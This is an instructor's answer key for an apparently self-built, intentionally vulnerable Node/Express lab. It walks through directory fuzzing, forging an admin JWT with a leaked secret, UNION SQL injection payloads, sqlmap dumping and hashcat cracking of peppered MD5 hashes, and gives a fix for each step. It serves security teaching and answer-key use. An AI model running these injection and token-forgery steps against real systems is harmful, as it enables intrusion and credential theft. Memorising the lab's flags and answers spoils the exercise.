# broken-concrypt — SOLUTION / answer key (instructor only)

**AuthVault** is an intentionally vulnerable Node/Express lab for a weekly section on
**A05 Security Misconfiguration** and **A02 Cryptographic Failures** (with A03 Injection and
A01 Broken Access Control appearing along the chain). It is one linear kill-chain: each step feeds
the next, so it reads like a real engagement rather than a bag of unrelated flags.

> Do not hand this file to students. Student-facing text is in `README.md`.

## The chain at a glance

| # | Flag base | OWASP | What the student does | Root cause |
|---|-----------|-------|------------------------|------------|
| F1 | `misconfig_exposed_config`  | **A05** | Fuzz dirs → find `/dev/backup/` autoindex → read `config.js` | Backup folder + directory listing left in web root |
| F2 | `crypto_jwt_forge_admin`    | **A02**/A01 | Forge an admin HS256 JWT with the leaked `JWT_SECRET` | Hardcoded signing secret in source (CWE-321/798) |
| F3 | `misconfig_swagger_exposed` | **A05** | Use admin token to open `/api-docs` (Swagger) | API docs/debug surface left on in prod (CWE-200/489) |
| F4 | `sqli_user_table_dump`      | **A03** | UNION-inject the `q` param the Swagger doc revealed | String-built SQL (CWE-89) |
| F5 | `crypto_weak_hash_cracked`  | **A02** | Dump `md5(pepper+pw)` hashes, crack offline, log in as victim | Fast unsalted-speed hash; pepper only secret-until-leaked (CWE-916/327) |

**The deliberate dead end:** `wordlists/usernames.txt` + `passwords.txt` contain **no working pair**,
and `/api/login` **rate-limits** (429 after 8 tries/min). Online brute force gets nothing — the lesson
is *stop grinding credentials, start doing recon*. The victim's real password (`sunshine`) is kept
**out** of `passwords.txt`; it is crackable only **offline** (it lives in `rockyou.txt`).

---

## Walkthrough (tools + commands)

Run the box: `npm ci && PORT=4000 node server.js` → `http://localhost:4000`.
Dev mode (no `CTFW_FLAG_KEY`) prints the base dev flags `FLAG{base}`; behind CTF Watch each student
gets their own `FLAG{base_<12hex>}`.

### F1 — directory listing → leaked config (A05 → A02)
A student first wastes time on login (see dead end), then fuzzes directories. `dir-list.txt` contains
the path `dev/backup` directly, so one single-level pass finds it (recursion also works):
```bash
ffuf -w wordlists/dir-list.txt -u http://localhost:4000/FUZZ -mc 200,301,302,403
#   -> dev/backup  (Apache-style autoindex)   [also: dev, then recurse into /dev/FUZZ]
curl -s http://localhost:4000/dev/backup/            # lists auth.js, config.js, notes.txt, package.json
curl -s http://localhost:4000/dev/backup/config.js   # F1 flag + the secrets
curl -s http://localhost:4000/dev/backup/auth.js     # shows md5(pepper+pw) and HS256 sign
curl -s http://localhost:4000/dev/backup/notes.txt   # breadcrumb: Swagger at /api-docs
```
`config.js` leaks `JWT_SECRET = authvault-staging-signing-key-2026` and
`PASSWORD_PEPPER = p3pp3r_v1_authvault`. **Flag F1** is a comment in that file.
**Fix:** serve only a `public/` dir, never autoindex, never keep source/secrets in the web root.

### F2 — forge an admin JWT (A02 / A01)
`auth.js` shows tokens are `HS256` JWTs signed with `JWT_SECRET`. Forge one with the leaked secret:
```bash
# with jwt_tool:
jwt_tool <any.jwt> -S hs256 -p 'authvault-staging-signing-key-2026' \
  -I -pc role -pv admin -pc username -pv attacker
# or jwt.io: header {"alg":"HS256","typ":"JWT"}, payload {"sub":99,"username":"x","role":"admin"},
#            signed with authvault-staging-signing-key-2026
curl -s http://localhost:4000/api/admin -H "Authorization: Bearer <forged>"   # F2 flag
```
**Fix:** secrets from env, rotate on leak; prefer short-lived asymmetric (RS256) tokens so a read-only
leak can't mint tokens; authorize on server-side state, not just a self-signed claim.

### F3 — Swagger left on in prod (A05)
The forged admin token unlocks the API docs the dev notes mentioned:
```bash
curl -s http://localhost:4000/api-docs -H "Authorization: Bearer <forged>"   # F3 flag + endpoint map
```
The OpenAPI doc documents `GET /api/admin/search?q=` and says `q` is matched with `LIKE %q%` — the
pointer to the injection. **Fix:** never ship Swagger/debug surfaces to prod; gate behind real authz.

### F4 — SQL injection in the documented search (A03)
```bash
# manual UNION (4 columns; secret flag lands in display_name):
curl -s -G http://localhost:4000/api/admin/search -H "Authorization: Bearer <forged>" \
  --data-urlencode "q=zz%' UNION SELECT id, label, value, 'x' FROM secrets--"        # F4 flag
# sqlmap:
sqlmap -u "http://localhost:4000/api/admin/search?q=1" \
  --headers="Authorization: Bearer <forged>" --dump -T users
```
A malformed `q` returns a **verbose error** (query + stack) — a second A05 finding.
**Fix:** parameterized queries; generic 500s in prod.

### F5 — dump hashes, crack offline, log in (A02)
Pull the password hashes through the same injection:
```bash
curl -s -G http://localhost:4000/api/admin/search -H "Authorization: Bearer <forged>" \
  --data-urlencode "q=zz%' UNION SELECT id, username, password_md5, role FROM users--"
# mjones -> <md5hex>   (this is md5(PASSWORD_PEPPER + password))
```
Hashes are `md5(pepper + password)`; you already have the pepper from F1. Crack with the pepper as a
known salt (`md5($salt.$pass)` = hashcat mode 20):
```bash
echo '<mjones_md5hex>:p3pp3r_v1_authvault' > h.txt
hashcat -m 20 h.txt rockyou.txt           # cracks instantly -> sunshine
# john:  echo '<md5hex>$p3pp3r_v1_authvault' ... format=dynamic_4  (md5($s.$p))
curl -s -X POST http://localhost:4000/api/login -H 'Content-Type: application/json' \
  -d '{"username":"mjones","password":"sunshine"}'                                   # F5 flag
```
**The crypto lesson:** the pepper only bought *secrecy-until-leaked*; it did nothing to slow a guess.
MD5 is fast, so the moment config leaked, the dictionary password fell in seconds.
**Fix:** a slow, salted KDF (bcrypt/scrypt/argon2), which stays expensive to crack *even after* an
attacker has every secret.

---

## Answer-key values

- **Leaked secrets:** `JWT_SECRET = authvault-staging-signing-key-2026`, `PASSWORD_PEPPER = p3pp3r_v1_authvault`
- **Hidden path (fuzzing):** `/dev/` → `/dev/backup/` (files: `auth.js`, `config.js`, `notes.txt`, `package.json`)
- **Admin-only doc:** `/api-docs` (also `/swagger.json`)
- **Injectable endpoint:** `GET /api/admin/search?q=` (4 columns: `id, username, display_name, role`)
- **Crack target:** user `mjones` / password `sunshine` (in rockyou, excluded from `passwords.txt`)
- **Hash scheme:** `md5(PASSWORD_PEPPER + password)` → hashcat `-m 20`, john `dynamic_4`
- **SQLi secret row:** `secrets.value = FLAG{sqli_user_table_dump}`

## Remediation build (show the contrast)

`SECURE=1 PORT=4000 node server.js` turns the box into the fixed version:
- `/dev/backup/*` → **404** (no backup in web root, no autoindex)
- `/api-docs` → **404** (docs off in prod)
- `/api/admin/search` uses a **parameterized** query (UNION yields nothing)
- passwords stored with **scrypt** (slow, salted) instead of `md5(pepper+pw)`

Secrets still ought to come from the environment — even the SECURE build keeps them in `config.js`
only to keep the lab self-contained; call that out in lecture.

## Verify

```bash
npm ci
PORT=4000 node server.js            # walk the chain above; each step yields its FLAG{...}
SECURE=1 PORT=4000 node server.js   # confirm /dev/backup + /api-docs 404 and the UNION returns nothing
```
